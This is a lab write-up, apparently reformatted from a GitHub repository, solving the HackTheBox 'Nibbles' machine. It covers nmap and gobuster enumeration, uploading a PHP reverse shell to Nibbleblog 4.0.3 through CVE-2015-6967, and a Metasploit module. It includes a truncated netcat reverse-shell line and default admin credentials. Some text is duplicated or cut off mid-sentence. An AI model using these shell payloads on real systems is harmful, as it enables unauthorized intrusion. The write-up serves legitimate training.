# Nibbles - Linux (Easy)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9684BA5F8247B30C`
> Repository: darth-web/HackTheBox
> Original path: Nibbles/Readme.md
> Source: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Nibbles/Readme.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

This box hosts a vulnerable version of Nibbleblog, an opensource CMS, as evident in the name - This box is easily exploited by Metasploit, which I will be covering. However, as always, I will be prioritizing manual exploitation. In this box, I will be abusing PHP plugins in Nibbleblog to call a reverse shell, giving me a user foothold in the process. My Privilege Escalation methodology involves manipulating backup scripts to gain root access.

## Concept

This box hosts a vulnerable version of Nibbleblog, an opensource CMS, as evident in the name - This box is easily exploited by Metasploit, which I will be covering. However, as always, I will be prioritizing manual exploitation. In this box, I will be abusing PHP plugins in Nibbleblog to call a reverse shell, giving me a user foothold in the process. My Privilege Escalation methodology involves manipulating backup scripts to gain root access.

## Objective

Reproduce the documented solution for Nibbles - Linux (Easy) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Enumeration
- Gobuster Recon
- Gobuster Recon (command 2)
- Manual Exploitation

## Tools

nmap, gobuster, netcat, file

## Phases

### enumeration: Enumeration

I began Enumeration by running an Nmap script, which was slightly underwhelming, only returning SSH (Port 22) and HTTP (Port 80).

```bash
sudo nmap -A -T4 -sV $machine_IP

-A - Aggresive Scan
-T4 - Aggresive Timing Template
-sV Version Scan
```

**Expected:** returning SSH (Port 22) and HTTP (Port 80).

### recon: Gobuster Recon

Enumerating Port 80, I ran gobuster against the target VM to discover directories to further my reconnaissance. The only result in the initial Gobuster scan was index.html. Navigating to this page returned a "Hello World" message. Opening the page source provided the first real indication of the target running on Nibbleblog. Following this, I re-ran the initial Gobuster scan, appending the /nibbleblog directory to the $machine_IP URL which returned more results this time around. The gobuster sca

```bash
gobuster dir -x "html, css, json, php, xml" -u "$machine_IP" -w "wordlist" 2> /dev/null -k -t 50

"-x" - flag to specify directory extensions
"-w" - specify wordlist
"2> /dev/null" - redirecting errors to /dev/null for cleaner output
"-k" - Skip SSL certificate verification
"-t 50" - 50 Threads
```

**Expected:** returned a "Hello World" message.

### recon: Gobuster Recon (command 2)

Enumerating Port 80, I ran gobuster against the target VM to discover directories to further my reconnaissance. The only result in the initial Gobuster scan was index.html. Navigating to this page returned a "Hello World" message. Opening the page source provided the first real indication of the target running on Nibbleblog. Following this, I re-ran the initial Gobuster scan, appending the /nibbleblog directory to the $machine_IP URL which returned more results this time around. The gobuster sca

Documented artifact:
====== Nibbleblog ======
Version: v4.0.3
Codename: Coffee
Release date: 2014-04-01
...

**Expected:** returned a "Hello World" message.

### exploitation: Manual Exploitation

The Curesec Proof of Concept (PoC) for Nibbleblog Code Execution covers CVE-2015-6967 and since we've got the Admin Credentials, we're able to manipulate the "My Image" Plugin - the CMS keeps the original extension that is not validated - this makes it possible to upload a PHP reverse shell from Pentest Monkey

Documented artifact:
&1|nc $machine_IP 8082 >/tmp/f"); ?>

### analysis: Replicating with Metasploit

Searching for Nibbleblog 4.0.3 provides us with the multi/http/nibbleblog_file_upload module on Metasploit. This module requires certain parameters to be set Running this module returns a user level command prompt, which can be manipulated to gain root access.

**Expected:** USERNAME - admin
PASSWORD - nibbles
TARGETURI - /nibbleblog/

## Source

- Repository: `darth-web/HackTheBox`
- Path: `Nibbles/Readme.md`
- Commit: `6b3727180d967815cad4c88509526ae037cb87e2`
- URL: https://github.com/darth-web/HackTheBox/blob/6b3727180d967815cad4c88509526ae037cb87e2/Nibbles/Readme.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
